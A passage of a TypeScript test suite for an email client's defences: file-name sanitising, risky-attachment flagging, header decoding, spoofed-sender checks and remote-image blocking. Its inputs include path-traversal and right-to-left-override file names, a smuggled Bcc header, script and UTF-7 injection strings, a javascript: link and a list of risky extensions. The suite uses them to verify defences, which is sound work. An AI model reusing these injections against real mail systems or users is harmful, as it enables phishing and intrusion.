  equal(byName.rules[0].matched, true, 'a rule on the file name sees it');
  const byType = await engine.rpc('filters.test', ref, draft(nodes('all', [condition('attachmentType', 'contains', 'msdownload')])));
  equal(byType.rules[0].matched, true, 'a rule on the file type sees it');
  const byCount = await engine.rpc('filters.test', ref, draft(nodes('all', [condition('attachmentCount', 'is', '1')])));
  deepEqual([byCount.rules[0].matched, byCount.rules[0].conditions[0].actual], [true, '1'], 'and it is counted once – the picture in the text is no attachment');
});

test('the paper clip before a message is downloaded: counted from what the server says about its parts', () => {
  type Part = Parameters<typeof countAttachments>[0];
  const part = (type: string, extra: Record<string, unknown> = {}): Part => ({ type, ...extra }) as Part;
  const named = (name: string) => ({ dispositionParameters: { filename: name } });
  const cases: [string, Part, number][] = [
    ['nothing', undefined, 0],
    ['a plain text', part('text/plain'), 0],
    ['text and HTML', part('multipart/alternative', { childNodes: [part('text/plain'), part('text/html')] }), 0],
    ['an attached file', part('multipart/mixed', { childNodes: [part('text/plain'), part('application/pdf', { disposition: 'attachment', ...named('a.pdf') })] }), 1],
    ['a picture shown in the text', part('multipart/related', { childNodes: [part('text/html'), part('image/png', { disposition: 'inline', id: '<logo@x>', ...named('logo.png') })] }), 0],
    ['a picture with an id and no name', part('multipart/related', { childNodes: [part('text/html'), part('image/jpeg', { id: '<p@x>' })] }), 0],
    ['a picture that is attached', part('multipart/mixed', { childNodes: [part('text/plain'), part('image/png', { disposition: 'attachment', id: '<p@x>', ...named('photo.png') })] }), 1],
    ['a program dressed as an inline part', part('multipart/related', { childNodes: [part('text/html'), part('application/x-msdownload', { disposition: 'inline', id: '<tool@x>', ...named('update.exe') })] }), 1],
    ['a drawing the reader cannot show', part('multipart/related', { childNodes: [part('text/html'), part('image/svg+xml', { disposition: 'inline', id: '<v@x>', ...named('v.svg') })] }), 1],
    ['a named text file', part('multipart/mixed', { childNodes: [part('text/plain'), part('text/plain', { ...named('notes.txt') })] }), 1],
    ['a signature', part('multipart/signed', { childNodes: [part('text/plain'), part('application/pgp-signature')] }), 0],
    ['a forwarded message, whatever is inside it', part('multipart/mixed', { childNodes: [part('text/plain'), part('message/rfc822', { childNodes: [part('multipart/mixed', { childNodes: [part('text/plain'), part('application/zip', { disposition: 'attachment' })] })] })] }), 1],
  ];
  for (const [what, structure, expected] of cases) equal(countAttachments(structure), expected, what);
});

const RISKY_NAME = 'invoice\u202Egpj.exe';

test('attachments: names from strangers, risky types and what can be opened', async () => {
  const encoded = (name: string): string => `=?UTF-8?B?${Buffer.from(name, 'utf8').toString('base64')}?=`;
  const files: [string, string, Buffer][] = [
    ['application/pdf', 'filename="invoice.pdf"', Buffer.from('%PDF-1.4 invoice')],
    ['image/png', 'filename="photo.png"', PNG],
    ['text/plain; charset=utf-8', 'filename="notes.txt"', Buffer.from('notes <b>bold</b> & more')],
    ['text/html; charset=utf-8', 'filename="page.html"', Buffer.from('<script>alert(1)</script><h1>Attached page</h1>')],
    ['image/svg+xml', 'filename="drawing.svg"', SVG_BYTES],
    ['application/octet-stream', 'filename="setup.exe"', Buffer.from('MZ\u0090\u0000', 'latin1')],
    ['application/vnd.ms-word.document.macroEnabled.12', 'filename="report.docm"', Buffer.from('PK\u0003\u0004')],
    ['application/octet-stream', `filename="${encoded(RISKY_NAME)}"`, Buffer.from('MZ')],
    ['application/octet-stream', 'filename="../../../etc/passwd.bat"', Buffer.from('@echo off')],
    ['application/octet-stream', 'filename="C:\\\\Windows\\\\evil.cmd"', Buffer.from('@echo off')],
    ['image/jpeg', 'filename="holiday.jpg.scr"', JPEG],
    ['text/plain', 'filename="CON.txt"', Buffer.from('device')],
    ['application/octet-stream', 'filename="trailing.exe. "', Buffer.from('MZ')],
    ['application/pdf', `filename*=UTF-8''%E2%82%AC%20Rechnung%202026.pdf`, Buffer.from('%PDF-1.4 euro')],
    ['application/pdf', `filename="${encoded('Übersicht März.pdf')}"`, Buffer.from('%PDF-1.4 umlaut')],
    ['text/plain', `filename*0="a-name-in-"; filename*1="two-pieces.txt"`, Buffer.from('pieces')],
    ['application/pdf', `filename="${'long-name-'.repeat(30)}.pdf"`, Buffer.from('%PDF-1.4 long')],
    ['application/zip', 'attachment', Buffer.from('PK\u0003\u0004')],
    ['application/x-msdownload', 'filename=".hidden.lnk"', Buffer.from('L\u0000')],
    ['text/plain', 'filename="shortcut.URL"', Buffer.from('[InternetShortcut]')],
  ];
  const parts = [leaf('text/plain; charset=utf-8', 'See the attachments.'), ...files.map(([type, name, content]) => file(type, name === 'attachment' ? 'attachment' : `attachment; ${name}`, content))];
  const { engine, ref } = await deliver(rawMail(multipart('mixed', parts), { subject: 'Attachments' }));
  const view = await engine.rpc('mail.open', ref, OPEN);
  equal(view.attachments.length, files.length, 'every attachment is listed');
  equal(view.meta.attachments, files.length, 'and counted in the list');
  const names = view.attachments.map((a) => a.filename);
  deepEqual(names.slice(0, 7), ['invoice.pdf', 'photo.png', 'notes.txt', 'page.html', 'drawing.svg', 'setup.exe', 'report.docm'], 'ordinary names are kept');
  for (const [index, name] of names.entries()) {
    excludes(name, /[\\/:*?"<>|\u0000-\u001f\u202a-\u202e\u2066-\u2069]/, `"${name}" has no path, drive or control character`);
    assert(name.length > 0 && name.length <= 150 && !name.startsWith('.') && !/[. ]$/.test(name), `"${name}" is a usable file name`);
    equal(name, safeFileName(name), `"${name}" is already in its safe form`);
    equal(view.attachments[index].risky, isRiskyFile(name), `the flag of "${name}" follows from its name`);
    equal(view.attachments[index].size, files[index][2].length, `the size of "${name}"`);
    equal(view.attachments[index].inline, false, 'attachments are not inline');
    equal(view.attachments[index].id, index, 'ids count from zero');
  }
  equal(names[7], 'invoicegpj.exe', 'a name written backwards to look like a picture shows what it is');
  assert(names[8].endsWith('passwd.bat') && names[9].endsWith('evil.cmd'), 'paths are flattened into the name');
  equal(names[10], 'holiday.jpg.scr', 'a double extension is shown in full');
  equal(names[11], '_CON.txt', 'a device name is defused');
  equal(names[12], 'trailing.exe', 'dots and spaces at the end are cut, so the real extension shows');
  equal(names[13], '€ Rechnung 2026.pdf', 'an encoded name (RFC 2231)');
  equal(names[14], 'Übersicht März.pdf', 'an encoded name (RFC 2047)');
  equal(names[15], 'a-name-in-two-pieces.txt', 'a name in pieces');
  assert(names[16].length === 150 && names[16].endsWith('.pdf'), 'a very long name is shortened but keeps its extension');
  equal(names[17], 'attachment-18.bin', 'a file without a name gets one that promises nothing');
  deepEqual(
    view.attachments.filter((a) => a.risky).map((a) => a.filename),
    ['page.html', 'drawing.svg', 'setup.exe', 'report.docm', 'invoicegpj.exe', names[8], names[9], 'holiday.jpg.scr', 'trailing.exe', names[18], 'shortcut.URL'],
    'everything that can run code is marked',
  );

  // Inside the sandbox: pictures and text can be previewed, nothing else – and nothing as a live page.
  const route = (kind: string, id: number): string => `${VIEW_SCHEME}://${view.token}/${kind}/${id}`;
  const preview = async (id: number): Promise<{ status: number; seen: Seen | null }> => {
    const page = await viewDocument(engine, route('preview', id));
    if (page.status !== 200) return { status: page.status, seen: null };
    equal(page.csp, VIEW_CSP, `the preview of "${names[id]}" carries the policy`);
    return { status: 200, seen: assertInert(page.body, '', `preview of ${names[id]}`, { document: true }) };
  };
  deepEqual([(await preview(0)).status, (await viewBytes(engine, route('att', 0))).status], [404, 404], 'a PDF is not shown inside the sandbox');
  const photo = await preview(1);
  deepEqual(photo.seen?.attributes.filter((a) => a.name === 'src').map((a) => a.value), [route('att', 1)], 'a picture is');
  assert((await viewBytes(engine, route('att', 1))).bytes.equals(PNG), 'with its bytes');
  equal((await preview(2)).seen?.text, 'notes <b>bold</b> & more', 'a text file is shown as text');
  const page = await preview(3);
  equal(page.seen?.text, '<script>alert(1)</script><h1>Attached page</h1>', 'an HTML file is shown as its source');
  assert(page.seen !== null && !page.seen.tags.includes('h1'), 'not as a page');
  equal((await viewBytes(engine, route('att', 3))).status, 415, 'and can never be loaded as one');
  deepEqual([(await preview(4)).status, (await viewBytes(engine, route('att', 4))).status], [404, 404], 'an SVG is not shown');
  deepEqual([(await preview(5)).status, (await preview(6)).status, (await preview(17)).status], [404, 404, 404], 'programs, office files and archives are not shown');
  equal((await viewBytes(engine, route('att', 10))).bytes.equals(JPEG), true, 'a picture is served by what it is, whatever it is called');

  // Opening with the program Windows chooses: never for files that can run code.
  engine.opened.length = 0;
  for (const attachment of view.attachments.filter((a) => a.risky)) await rejects(engine.rpc('mail.openAttachment', ref, attachment.id), 'RISKY', `"${attachment.filename}" is not opened directly`);
  deepEqual(engine.opened, [], 'nothing was handed to Windows');
  await engine.rpc('mail.openAttachment', ref, 0);
  equal(engine.opened.length, 1, 'a PDF is opened');
  assert(path.basename(engine.opened[0]).endsWith('-invoice.pdf'), 'under its own name');
  equal(await fs.readFile(engine.opened[0], 'utf8'), '%PDF-1.4 invoice', 'with its content');
  assert(!engine.opened[0].toLowerCase().startsWith(engine.dir.toLowerCase()), 'from a temporary folder, not from the data folder');
  await rejects(engine.rpc('mail.openAttachment', ref, 99), 'NOT_FOUND', 'an attachment that does not exist');
  await rejects(engine.rpc('mail.openAttachment', ref, 'x' as never), 'NOT_FOUND', 'an id that is no number');
  await rejects(engine.rpc('mail.openAttachment', ref, -1), 'NOT_FOUND', 'a negative id');

  // Saving: only where the user says, never over existing files.
  const dir = await tempDir('attachments');
  engine.dialog.save = null;
  equal(await engine.rpc('mail.saveAttachment', ref, 5), null, 'a cancelled dialog saves nothing');
  engine.dialog.save = path.join(dir, 'chosen name.bin');
  equal(await engine.rpc('mail.saveAttachment', ref, 5), engine.dialog.save, 'a risky file can be saved on purpose');
  assert((await fs.readFile(engine.dialog.save)).equals(files[5][2]), 'with its bytes');
  engine.dialog.save = null;
  engine.dialog.folder = null;
  equal(await engine.rpc('mail.saveAllAttachments', ref), 0, 'saving all needs a folder');
  const all = path.join(dir, 'all');
  await fs.mkdir(all);
  engine.dialog.folder = all;
  equal(await engine.rpc('mail.saveAllAttachments', ref), files.length, 'all attachments are saved');
  const saved = (await fs.readdir(all)).sort();
  deepEqual(saved, [...names].sort(), 'each under its safe name, directly in the chosen folder');
  equal((await fs.readdir(dir)).sort().join('|'), ['all', 'chosen name.bin'].join('|'), 'nothing was written next to it');
  equal(await engine.rpc('mail.saveAllAttachments', ref), files.length, 'saving again');
  const twice = await fs.readdir(all);
  equal(twice.length, files.length * 2, 'adds numbered copies instead of overwriting');
  assert(twice.includes('invoice (2).pdf') && twice.includes('trailing (2).exe'), 'named "name (2).ext"');
  assert((await fs.readFile(path.join(all, 'invoice.pdf'), 'utf8')) === '%PDF-1.4 invoice', 'the first copies are untouched');
  engine.dialog.folder = null;
  await engine.rpc('mail.closeView', view.token);
});

test('file names: what counts as risky and what a safe name looks like', () => {
  for (const name of ['a.exe', 'A.EXE', 'a.scr', 'a.bat', 'a.cmd', 'a.com', 'a.pif', 'a.ps1', 'a.vbs', 'a.js', 'a.jse', 'a.wsf', 'a.hta', 'a.msi', 'a.jar', 'a.lnk', 'a.url', 'a.reg', 'a.dll', 'a.iso', 'a.img', 'a.vhd', 'a.docm', 'a.xlsm', 'a.pptm', 'a.one', 'a.chm', 'a.html', 'a.htm', 'a.svg', 'a.xhtml', 'photo.jpg.exe', 'a.exe ', '.exe', 'a.b.c.SCR']) equal(isRiskyFile(name), true, `${name} is risky`);
  for (const name of ['a.pdf', 'a.png', 'a.jpg', 'a.txt', 'a.docx', 'a.xlsx', 'a.zip', 'a.eml', 'a.ics', 'a.csv', 'exe', 'a.exe.txt', 'a', '', 'readme']) equal(isRiskyFile(name), false, `${name || 'an empty name'} is not`);
  const cases: [string, string][] = [
    ['report.pdf', 'report.pdf'],
    ['../../etc/passwd', '__.._etc_passwd'],
    ['..\\..\\Windows\\win.ini', '__.._Windows_win.ini'],
    ['C:\\Users\\x\\a.txt', 'C__Users_x_a.txt'],
    ['a:b*c?d"e<f>g|h.txt', 'a_b_c_d_e_f_g_h.txt'],
    ['name\u0000with\u0007control\u001fchars.txt', 'namewithcontrolchars.txt'],
    ['tab\there.txt', 'tab_here.txt'],
    ['line\r\nbreak.txt', 'line__break.txt'],
    ['...hidden', '_hidden'],
    ['.htaccess', '_htaccess'],
    ['trailing.dots...', 'trailing.dots'],
    ['trailing space.txt   ', 'trailing space.txt'],
    ['evil.exe. . .', 'evil.exe'],
    ['CON', '_CON'],
    ['nul.txt', '_nul.txt'],
    ['NUL .txt', '_NUL .txt'],
    ['aux  .tar.gz', '_aux  .tar.gz'],
    ['nullable.txt', 'nullable.txt'],
    ['COM1.exe', '_COM1.exe'],
    ['lpt9', '_lpt9'],
    ['console.txt', 'console.txt'],
    ['\u202Etxt.exe', 'txt.exe'],
    ['a\u2066b\u2069.txt', 'ab.txt'],
    ['', 'file'],
    ['   ', 'file'],
    ['...', '_'],
  ];
  for (const [given, expected] of cases) equal(safeFileName(given), expected, JSON.stringify(given));
  equal(safeFileName('', 'attachment-1.bin'), 'attachment-1.bin', 'the fallback is used for an empty name');
  const long = safeFileName(`${'x'.repeat(400)}.tar.gz`);
  deepEqual([long.length, long.endsWith('.gz')], [150, true], 'a long name keeps its extension');
  equal(safeFileName('y'.repeat(400)).length, 150, 'a long name without one is simply cut');
});

test('character sets and encoded headers', async () => {
  const b = (text: string, charset: BufferEncoding = 'utf8'): string => Buffer.from(text, charset).toString('base64');
  const cases: { what: string; raw: Buffer; subject: string; from?: string; body: string }[] = [
    {
      what: 'ISO-8859-1, quoted-printable',
      raw: rawMail(leaf('text/plain; charset=iso-8859-1', 'Gr=FC=DFe aus K=F6ln =\nohne Umbruch =3D gleich', ['Content-Transfer-Encoding: quoted-printable']), { subject: '=?ISO-8859-1?Q?Gr=FC=DFe_aus_K=F6ln?=', from: '=?ISO-8859-1?Q?J=FCrgen_M=FCller?= <juergen@example.net>' }),
      subject: 'Grüße aus Köln',
      from: 'Jürgen Müller',
      body: 'Grüße aus Köln ohne Umbruch = gleich',
    },
    {
      what: 'UTF-8, base64',
      raw: rawMail(leaf('text/plain; charset="UTF-8"', base64Lines(Buffer.from('Ünïcödé – „Zitat“ – 日本語 – 🐟', 'utf8')), ['Content-Transfer-Encoding: base64']), { subject: `=?UTF-8?B?${b('Ünïcödé 🐟 日本語')}?=`, from: `=?utf-8?b?${b('山田 太郎')}?= <yamada@example.net>` }),
      subject: 'Ünïcödé 🐟 日本語',
      from: '山田 太郎',
      body: 'Ünïcödé – „Zitat“ – 日本語 – 🐟',
    },
    {
      what: 'Windows-1252, eight-bit',
      raw: rawMail(leaf('text/plain; charset=windows-1252', Buffer.from([0x80, 0x20, 0x31, 0x30, 0x30, 0x20, 0x96, 0x20, 0x93, 0x71, 0x75, 0x6f, 0x74, 0x65, 0x64, 0x94, 0x20, 0x85]), ['Content-Transfer-Encoding: 8bit']), { subject: '=?windows-1252?Q?=80_100_=96_Angebot?=' }),
      subject: '€ 100 – Angebot',
      body: '€ 100 – “quoted” …',
    },
    {
      // Very common: a program writes Windows-1252 and calls it ISO-8859-1. The encoding standard reads it as what it is.
      what: 'Windows-1252 that calls itself ISO-8859-1',
      raw: rawMail(leaf('text/plain; charset=iso-8859-1', 'It=92s =93quoted=94 =97 5 =80 =85 caf=E9', ['Content-Transfer-Encoding: quoted-printable']), { subject: '=?iso-8859-1?Q?It=92s_=84here=93_=96_5_=80?=', from: '=?iso-8859-1?B?kkFubmGS?= <anna@example.net>' }),
      subject: 'It’s „here“ – 5 €',
      from: '’Anna’',
      body: 'It’s “quoted” — 5 € … café',
    },
    {
      what: 'ISO-8859-15',
      raw: rawMail(leaf('text/plain; charset=ISO-8859-15', Buffer.from([0xa4, 0x20, 0xbd, 0x75, 0x76, 0x72, 0x65]), ['Content-Transfer-Encoding: 8bit']), { subject: '=?ISO-8859-15?Q?Prix_:_5_=A4?=' }),
      subject: 'Prix : 5 €',
      body: '€ œuvre',
    },
    {
      what: 'Shift_JIS',
      raw: rawMail(leaf('text/plain; charset=Shift_JIS', Buffer.from([0x93, 0xfa, 0x96, 0x7b, 0x8c, 0xea]), ['Content-Transfer-Encoding: 8bit']), { subject: '=?Shift_JIS?B?k/qWe4zq?=' }),
      subject: '日本語',
      body: '日本語',
    },
    {
      what: 'KOI8-R',
      raw: rawMail(leaf('text/plain; charset=koi8-r', Buffer.from([0xf0, 0xd2, 0xc9, 0xd7, 0xc5, 0xd4]), ['Content-Transfer-Encoding: 8bit']), { subject: '=?KOI8-R?B?8NLJ18XU?=' }),
      subject: 'Привет',
      body: 'Привет',
    },
    {
      what: 'an encoded word split in two',
      raw: rawMail(leaf('text/plain; charset=utf-8', 'x'), { subject: `=?UTF-8?B?${b('Ein langer Betreff mit ')}?=\r\n =?UTF-8?B?${b('Umlauten: äöü')}?=` }),
      subject: 'Ein langer Betreff mit Umlauten: äöü',
      body: 'x',
    },
    {
      what: 'encoded words of different character sets',
      raw: rawMail(leaf('text/plain; charset=utf-8', 'x'), { subject: '=?ISO-8859-1?Q?Gr=FC=DFe?= and =?UTF-8?Q?=E2=82=AC?= plain' }),
      subject: 'Grüße and € plain',
      body: 'x',
    },
    {
      what: 'a line break and control characters hidden in the subject',
      raw: rawMail(leaf('text/plain; charset=utf-8', 'x'), { subject: `=?UTF-8?B?${b('Hello\r\nBcc: victim@example.org\u0000\u0007 \u202Etxt.exe')}?=` }),
      subject: 'Hello\r\nBcc: victim@example.org txt.exe'.replace(/\r\n/, '\r\n'),
      body: 'x',
    },
    {
      what: 'a character set that does not exist',
      raw: rawMail(leaf('text/plain; charset=x-klingon-9', 'Readable ASCII text'), { subject: '=?x-klingon-9?Q?Still_readable?=' }),
      subject: 'Still readable',
      body: 'Readable ASCII text',
    },
    {
      what: 'no character set at all',
      raw: rawMail(leaf('text/plain', 'Plain ASCII without a declaration'), { subject: 'No charset' }),
      subject: 'No charset',
      body: 'Plain ASCII without a declaration',
    },
  ];
  for (const c of cases) {
    const { engine, ref } = await deliver(c.raw);
    const view = await engine.rpc('mail.open', ref, OPEN);
    if (c.what.startsWith('a line break')) {
      excludes(view.meta.subject, /[\u0000-\u0008\u000b\u000c\u000e-\u001f\u007f\u202a-\u202e]/, `${c.what}: no control or direction characters reach the list`);
      includes(view.meta.subject, 'Hello', `${c.what}: the text is there`);
      includes(view.meta.subject, 'txt.exe', `${c.what}: in its real order`);
      deepEqual(view.meta.bcc, [], `${c.what}: and no header was smuggled in`);
    } else equal(view.meta.subject, c.subject, `${c.what}: subject`);
    if (c.from) equal(view.meta.from[0]?.name, c.from, `${c.what}: sender name`);
    const { seen } = await documentOf(engine, view, c.what);
    equal(seen.text.trim(), c.body, `${c.what}: text`);
    equal(view.mode, 'text', `${c.what}: shown as text`);
    await engine.rpc('mail.closeView', view.token);
  }
  // HTML in an old character set, declared in the part and contradicted by a <meta>.
  const html = rawMail(leaf('text/html; charset=iso-8859-1', Buffer.from('<html><head><meta charset="utf-7"><meta http-equiv="Content-Type" content="text/html; charset=utf-7"></head><body><p>Stra\xdfe +ADw-script+AD4-alert(1)+ADw-/script+AD4-</p></body></html>', 'latin1'), ['Content-Transfer-Encoding: 8bit']), { subject: 'HTML latin' });
  const { engine, ref } = await deliver(html);
  const view = await engine.rpc('mail.open', ref, OPEN);
  const { body, seen } = await documentOf(engine, view, 'latin HTML');
  equal(seen.text.trim(), 'Straße +ADw-script+AD4-alert(1)+ADw-/script+AD4-', 'the part decides the character set; UTF-7 tricks stay text');
  includes(body, '<meta charset="utf-8">', 'and the document is always UTF-8');
  equal(view.removed.scripts, 0, 'there was no script to remove');
});

test('what is shown around a message: sender checks, unsubscribing and receipts', async () => {
  const { engine, account } = await mailbox();
  const book = (await engine.rpc('vault.data')).addressBooks[0];
  await engine.rpc('contacts.save', {
    bookId: book.id, fullName: 'Known Person', prefix: '', firstName: 'Known', middleName: '', lastName: 'Person', suffix: '', nickname: '', organization: '', department: '', title: '',
    emails: [{ value: 'known@example.net', type: 'work', pref: true }], phones: [], addresses: [], urls: [], birthday: '', anniversary: '', notes: '', categories: [], favorite: false,
  });
  const open = async (options: { subject?: string; from?: string; extra?: string[] }, folder = 'INBOX', flags: string[] = []): Promise<MessageView> => {
    const { ref } = await deliver(rawMail(leaf('text/plain; charset=utf-8', 'Body'), options), folder, flags);
    return engine.rpc('mail.open', ref, OPEN);
  };
  equal((await open({ from: '"Known Person" <KNOWN@example.net>' })).senderKnown, true, 'a sender from the address book is known');
  equal((await open({ from: '"Known Person" <known@example.org>' })).senderKnown, false, 'the same name with another address is not');
  const spoofs: [string, boolean][] = [
    ['"service@paypal.com" <attacker@evil.example>', true],
    ['"PayPal <service@paypal.com>" <attacker@evil.example>', true],
    ['"service@paypal.com" <service@mail.paypal.com>', false],
    ['"Anna (anna@example.net)" <anna@example.net>', false],
    ['"Just a name" <someone@example.net>', false],
    ['<bare@example.net>', false],
  ];
  for (const [from, expected] of spoofs) equal((await open({ from })).nameSpoof, expected, `${from}`);

  const list = await open({ extra: ['List-Unsubscribe: <https://news.example/unsubscribe?u=1>, <mailto:leave@news.example?subject=unsubscribe>', 'List-Unsubscribe-Post: List-Unsubscribe=One-Click', 'List-Id: News <news.example>'] });
  deepEqual(list.listUnsubscribe, { url: 'https://news.example/unsubscribe?u=1', mailto: 'mailto:leave@news.example?subject=unsubscribe', oneClick: true }, 'a newsletter says how to leave it');
  equal(list.meta.unsubscribe, true, 'and the list knows');
  deepEqual((await open({ extra: ['List-Unsubscribe: <javascript:alert(1)>, <file:///c:/x>'] })).listUnsubscribe?.url ?? '', '', 'only web and mail addresses are offered for unsubscribing');

  const receipt = ['Disposition-Notification-To: "Curious Sender" <curious@example.net>'];
  equal((await open({ extra: receipt })).receiptTo, '', 'a read receipt is not even offered by default');
  await engine.rpc('settings.update', { privacy: { readReceipts: 'ask' } });
  equal((await open({ extra: receipt })).receiptTo, 'curious@example.net', 'when receipts are set to "ask", the window learns who wants one');
  equal((await open({ extra: receipt }, 'INBOX', ['$MDNSent'])).receiptTo, '', 'but not for a message that was answered already');
  await engine.rpc('settings.update', { privacy: { readReceipts: 'never' } });
  const junk = await open({ subject: 'In junk' }, 'Junk');
  deepEqual([junk.role, junk.folderName], ['junk', 'Junk'], 'the role and name of the folder');
  equal(junk.accountName, account.name, 'the account');
});

test('remote pictures: asked for by default, never loaded behind the reader\'s back', async () => {
  const { engine } = await mailbox();
  const cdn = await httpMock((request, response) => {
    response.writeHead(200, { 'Content-Type': 'image/png', 'Set-Cookie': `seen=${request.url}` });
    response.end(PNG);
  });
  const requested = (): string[] => cdn.requests.map((r) => r.url.split('?')[0]).sort();
  const browse = async (ref: MessageRef, options: Partial<OpenOptions> = {}): Promise<{ view: MessageView; pictures: number }> => {
    const view = await engine.rpc('mail.open', ref, { ...OPEN, ...options });
    const { body } = await documentOf(engine, view, 'newsletter');
    const loaded = await loadPictures(engine, body);
    for (const [url, status] of loaded) equal(status, 200, `${url} is served`);
    return { view, pictures: loaded.size };
  };
  const newsletter = (sender: string): Buffer => rawMail(leaf('text/html; charset=utf-8', newsletterHtml(cdn.origin)), { subject: 'The autumn trails are calling', from: `"Northwind Outdoors" <${sender}>` });
  const { ref } = await deliver(newsletter('news@northwind-outdoors.example'));

  // 1. The default: placeholders, nothing fetched.
  const first = await browse(ref);
  deepEqual([first.view.remoteImages, first.view.trackersBlocked, first.view.imagesLoaded, first.pictures], [3, 2, false, 0], 'three pictures and two pixels are found; nothing is loaded');
  deepEqual(requested(), [], 'the sender learns nothing from the message being opened');

  // 2. Allowed once.
  const once = await browse(ref, { loadImages: true });
  deepEqual([once.view.remoteImages, once.view.trackersBlocked, once.view.imagesLoaded, once.pictures], [3, 2, true, 3], 'the three pictures are loaded through the sandbox');
  deepEqual(requested(), ['/hero-autumn.jpg', '/merino-crew.jpg', '/pack-fjell38.jpg'], 'exactly those were fetched – the pixels never');
  for (const request of cdn.requests) deepEqual(Object.keys(request.headers).sort(), ['accept', 'accept-encoding', 'connection', 'host', 'user-agent'], 'without cookie or referrer');
  cdn.requests.length = 0;

  // 3. Opening it again is back to the default.
  equal((await browse(ref)).pictures, 0, 'allowing once is not remembered');
  deepEqual(requested(), [], 'nothing fetched');

  // 4. Trackers blocked or not is the reader's choice.
  await engine.rpc('settings.update', { privacy: { blockTrackers: false } });
  const unprotected = await browse(ref, { loadImages: true });
  deepEqual([unprotected.view.remoteImages, unprotected.view.trackersBlocked, unprotected.pictures], [5, 0, 5], 'with tracker blocking off, the pixels are ordinary pictures');
  assert(requested().includes('/open.gif') && requested().includes('/metrics/pixel.png'), 'and are fetched when pictures are allowed');
  deepEqual((await browse(ref)).pictures, 0, 'but still not without being asked');
  await engine.rpc('settings.update', { privacy: { blockTrackers: true } });
  cdn.requests.length = 0;

  // 5. Always for this sender.
  await engine.rpc('mail.allowImages', 'news@northwind-outdoors.example', true);
  const trusted = await browse(ref);
  deepEqual([trusted.view.imagesLoaded, trusted.pictures], [true, 3], 'pictures of a sender that was allowed are loaded without asking');
  const { ref: other } = await deliver(newsletter('offers@other-shop.example'));
  equal((await browse(other)).pictures, 0, 'another sender is not');
  await engine.rpc('mail.allowImages', '@other-shop.example', true);
  equal((await browse(other)).pictures, 3, 'a whole domain can be allowed');
  await engine.rpc('mail.allowImages', 'offers@other-shop.example', false);
  equal((await browse(other)).pictures, 0, 'and one of its addresses excluded again');
  cdn.requests.length = 0;

  // 6. In the junk folder nothing is loaded on its own, whatever was allowed.
  const { ref: junk } = await deliver(newsletter('news@northwind-outdoors.example'), 'Junk');
  await engine.rpc('settings.update', { privacy: { remoteImages: 'always' } });
  equal((await browse(ref)).pictures, 3, '"always" loads pictures in ordinary folders');
  cdn.requests.length = 0;
  const inJunk = await browse(junk);
  deepEqual([inJunk.view.role, inJunk.view.imagesLoaded, inJunk.pictures], ['junk', false, 0], 'but not in junk');
  deepEqual(requested(), [], 'nothing fetched for junk');
  equal((await browse(junk, { loadImages: true })).pictures, 3, 'unless the reader asks for it for this one message');
  cdn.requests.length = 0;

  // 7. "Never" means never.
  await engine.rpc('settings.update', { privacy: { remoteImages: 'never' } });
  const never = await browse(ref, { loadImages: true });
  deepEqual([never.view.imagesLoaded, never.pictures, never.view.remoteImages], [false, 0, 3], '"never" wins over a request and over allowed senders');
  deepEqual(requested(), [], 'nothing fetched');
  await engine.rpc('settings.update', { privacy: { remoteImages: 'ask' } });
  await engine.rpc('imageRules.delete', 'news@northwind-outdoors.example');
  await engine.rpc('imageRules.delete', '@other-shop.example');
  await engine.rpc('imageRules.delete', 'offers@other-shop.example');
  equal((await browse(ref)).pictures, 0, 'with the rules gone, the default is back');
});

test('messages inside messages, and parts that try to end the document', async () => {
  const inner = rawMail(
    multipart('mixed', [leaf('text/html; charset=utf-8', `<p>INNER-HTML</p><script>alert('inner')</script><img src="https://pics.example/inner.png" alt="inner picture">`), file('application/octet-stream', 'attachment; filename="inner.exe"', Buffer.from('MZ'))]),
    { subject: 'Inner message', from: '"Inner Sender" <inner@example.net>' },
  );
  // Forwarded as a file: the outer message shows its own text only; the inner one is an attachment that is shown as source.
  const attached = multipart('mixed', [leaf('text/plain; charset=utf-8', 'OUTER-TEXT'), { headers: ['Content-Type: message/rfc822', 'Content-Disposition: attachment; filename="forwarded.eml"'], body: inner }]);
  const first = await deliver(rawMail(attached, { subject: 'Forwarded as a file' }));
  const engine = first.engine;
  const asFile = await engine.rpc('mail.open', first.ref, OPEN);
  deepEqual(asFile.attachments.map((a) => [a.filename, a.mimeType, a.risky, a.size]), [['forwarded.eml', 'message/rfc822', false, inner.length]], 'the forwarded message is one attachment');
  deepEqual([asFile.mode, asFile.hasHtml, asFile.removed.scripts, asFile.remoteImages], ['text', false, 0, 0], 'nothing of it becomes part of the message');
  const outer = await documentOf(engine, asFile, 'forwarded as a file');
  equal(outer.seen.text.trim(), 'OUTER-TEXT', 'the message shows its own text');
  const preview = await viewDocument(engine, `${VIEW_SCHEME}://${asFile.token}/preview/0`);
  equal(preview.csp, VIEW_CSP, 'the preview of the forwarded message carries the policy');
  const previewSeen = assertInert(preview.body, '', 'preview of a forwarded message', { document: true });
  includes(previewSeen.text, `<p>INNER-HTML</p><script>alert('inner')</script>`, 'and shows it as source');
  includes(previewSeen.text, 'Subject: Inner message', 'with its headers');
  // Forwarded inside the text: its content is part of the message – and cleaned like the rest; its files are listed.
  const inline = multipart('mixed', [leaf('text/plain; charset=utf-8', 'OUTER-TEXT'), { headers: ['Content-Type: message/rfc822'], body: inner }]);
  const second = await deliver(rawMail(inline, { subject: 'Forwarded inside' }));
  const inside = await engine.rpc('mail.open', second.ref, OPEN);
  deepEqual(inside.attachments.map((a) => [a.filename, a.risky]), [['inner.exe', true]], 'the file of the inner message is listed, and marked');
  deepEqual([inside.mode, inside.removed.scripts, inside.remoteImages, inside.imagesLoaded], ['html', 1, 1, false], 'its script is removed, its picture blocked');
  const merged = await documentOf(engine, inside, 'forwarded inside');
  for (const text of ['OUTER-TEXT', 'INNER-HTML', 'Inner message', 'Inner Sender']) includes(merged.seen.text, text, `the reader sees "${text}"`);
  assert(inside.links.some((l) => l.url === 'mailto:inner@example.net' && !l.mismatch), 'and can write to its sender');
  excludes(merged.body, /alert\('inner'\)|pics\.example\/inner\.png"/, 'without the script and without a picture address that would be fetched');

  // Several HTML parts are shown one after the other; none of them can end the document for the others.
  const parts = multipart('mixed', [
    leaf('text/html; charset=utf-8', '<p>FIRST</p>'),
    leaf('text/html; charset=utf-8', `</div></body></html><script>alert(2)</script><style>p{background:url(https://pics.example/second.png)}</style><p onclick="alert(3)">SECOND</p>`),
    leaf('text/plain; charset=utf-8', 'INLINE <b>TEXT</b> PART', ['Content-Disposition: inline; filename="note.txt"']),
  ]);
  const third = await deliver(rawMail(parts, { subject: 'Several parts' }));
  const several = await engine.rpc('mail.open', third.ref, OPEN);
